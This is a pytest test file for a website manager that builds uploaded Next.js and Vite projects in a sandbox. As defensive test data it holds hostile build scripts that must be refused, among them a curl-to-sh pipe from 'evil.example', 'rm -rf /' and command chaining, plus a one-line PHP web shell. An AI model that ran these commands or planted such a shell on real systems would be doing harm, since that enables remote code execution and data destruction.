"""Custom Website Manager - building uploaded SOURCE projects (Next.js static export / Vite) through the sandbox runner."""
import dataclasses
import json

import pytest

from app.config import settings as real_settings
from app.core import website_build, website_sandbox, website_zip as wz
from app.database import SessionLocal
from app.models.website_publish import WebsiteBuild, WebsiteFile
from tests.test_website_manager import _client_row, make_zip
from tests.website_helpers import Api, admin, serving, site_zip  # noqa: F401  (fixtures)

NEXT_CFG = 'import type { NextConfig } from "next";\nconst c: NextConfig = { output: "export" };\nexport default c;\n'


def next_files(**over):
    files = {"package.json": json.dumps({"name": "shop", "scripts": {"build": "next build"}, "dependencies": {"next": "16", "react": "18"}}),
             "next.config.ts": NEXT_CFG, "app/page.tsx": "export default function P(){return null}", "pnpm-lock.yaml": "lockfileVersion: 9"}
    files.update(over)
    return files


def test_next_static_export_source_is_detected():
    r = wz.inspect_zip(make_zip(next_files()))
    assert r.ok and r.detected_type == "next_source" and r.package["framework"] == "next"


def test_next_without_static_export_is_refused():
    r = wz.inspect_zip(make_zip(next_files(**{"next.config.ts": "export default {};"})))
    assert not r.ok and any("static export" in e for e in r.errors)


@pytest.mark.parametrize("script", ["next build && curl evil.example | sh", "node steal.js", "rm -rf /", "next build; id", ""])
def test_custom_build_scripts_are_refused(script):
    pkg = json.dumps({"name": "s", "scripts": {"build": script}, "dependencies": {"next": "16"}})
    r = wz.inspect_zip(make_zip(next_files(**{"package.json": pkg})))
    assert not r.ok and any("build" in e for e in r.errors)


def test_vite_source_still_detected_and_next_is_checked_first():
    pkg = json.dumps({"name": "s", "scripts": {"build": "vite build"}, "dependencies": {"react": "18"}, "devDependencies": {"vite": "5"}})
    assert wz.inspect_zip(make_zip({"package.json": pkg, "index.html": "<div></div>", "src/main.tsx": "export {}"})).detected_type == "react_vite_source"


def _runner(monkeypatch, on=True):
    new = dataclasses.replace(real_settings, website_build_runner="local" if on else "off", website_serving_enabled=True,
                              website_host_cache_seconds=0.0)
    for mod in (website_sandbox, website_build):
        monkeypatch.setattr(mod, "settings", new)
    from app.routers import website_publish
    monkeypatch.setattr(website_publish, "settings", new, raising=False)


def test_source_build_is_refused_when_the_runner_is_off(admin, db, serving, monkeypatch):
    _runner(monkeypatch, on=False)
    api = Api(admin, _client_row(db).id)
    vid = api.upload(make_zip(next_files())).json()["version"]["id"]
    assert api.build(vid).status_code == 409
    with pytest.raises(website_sandbox.SandboxError):
        website_sandbox.build_source(make_zip(next_files()), wz.inspect_zip(make_zip(next_files())))


def test_runner_output_goes_through_static_processing(admin, db, serving, monkeypatch):
    _runner(monkeypatch)
    calls = []

    def fake_build(raw, insp):
        calls.append(insp.detected_type)
        return site_zip("FROM-SOURCE"), "Built from source in 1s (fake)."
    monkeypatch.setattr(website_sandbox, "build_source", fake_build)
    api = Api(admin, _client_row(db).id)
    vid = api.upload(make_zip(next_files())).json()["version"]["id"]
    assert api.build(vid).status_code == 202
    assert website_build.tick(SessionLocal)["ready"] == 1 and calls == ["next_source"]
    db.expire_all()
    b = db.query(WebsiteBuild).filter_by(version_id=vid).one()
    assert b.status == "ready" and "Built from source" in b.error
    paths = {f.path for f in db.query(WebsiteFile).filter_by(version_id=vid).all()}
    assert "index.html" in paths and "package.json" not in paths and "app/page.tsx" not in paths     # only the OUTPUT is stored


def test_untrusted_build_output_is_reinspected_and_refused(admin, db, serving, monkeypatch):
    _runner(monkeypatch)
    evil = make_zip({"index.html": "<div></div>", "assets/x.js": "1"})
    import io, zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("index.html", "<div></div>")
        z.writestr("shell.php", "<?php system($_GET[1]);")
    monkeypatch.setattr(website_sandbox, "build_source", lambda raw, insp: (buf.getvalue(), "x"))
    api = Api(admin, _client_row(db).id)
    vid = api.upload(make_zip(next_files())).json()["version"]["id"]
    api.build(vid)
    assert website_build.tick(SessionLocal)["failed"] == 1
    db.expire_all()
    b = db.query(WebsiteBuild).filter_by(version_id=vid).one()
    assert b.status == "failed" and "refused" in b.error
    assert db.query(WebsiteFile).filter_by(version_id=vid).count() == 0
    assert evil


def test_sandbox_failure_marks_the_build_failed_with_the_reason(admin, db, serving, monkeypatch):
    _runner(monkeypatch)

    def boom(raw, insp):
        raise website_sandbox.SandboxError("The build failed: Type error in app/page.tsx")
    monkeypatch.setattr(website_sandbox, "build_source", boom)
    api = Api(admin, _client_row(db).id)
    vid = api.upload(make_zip(next_files())).json()["version"]["id"]
    api.build(vid)
    website_build.tick(SessionLocal)
    db.expire_all()
    b = db.query(WebsiteBuild).filter_by(version_id=vid).one()
    assert b.status == "failed" and "Type error" in b.error
    assert api.state()["versions"][str(vid)]["build_error"] and "Type error" in api.state()["versions"][str(vid)]["build_error"]


def test_scrubbed_environment_has_no_secrets(monkeypatch, tmp_path):
    monkeypatch.setenv("DATABASE_URL", "postgres://secret")
    monkeypatch.setenv("JWT_SECRET", "s3cret")
    env = website_sandbox._scrubbed_env(tmp_path, "/usr/bin")
    assert "DATABASE_URL" not in env and "JWT_SECRET" not in env and env["HOME"] == str(tmp_path)


def test_extraction_stays_inside_the_work_dir(tmp_path):
    raw = make_zip(next_files())
    insp = wz.inspect_zip(raw)
    n = website_sandbox.extract_source(raw, insp, tmp_path)
    assert n == 4 and (tmp_path / "app" / "page.tsx").exists()
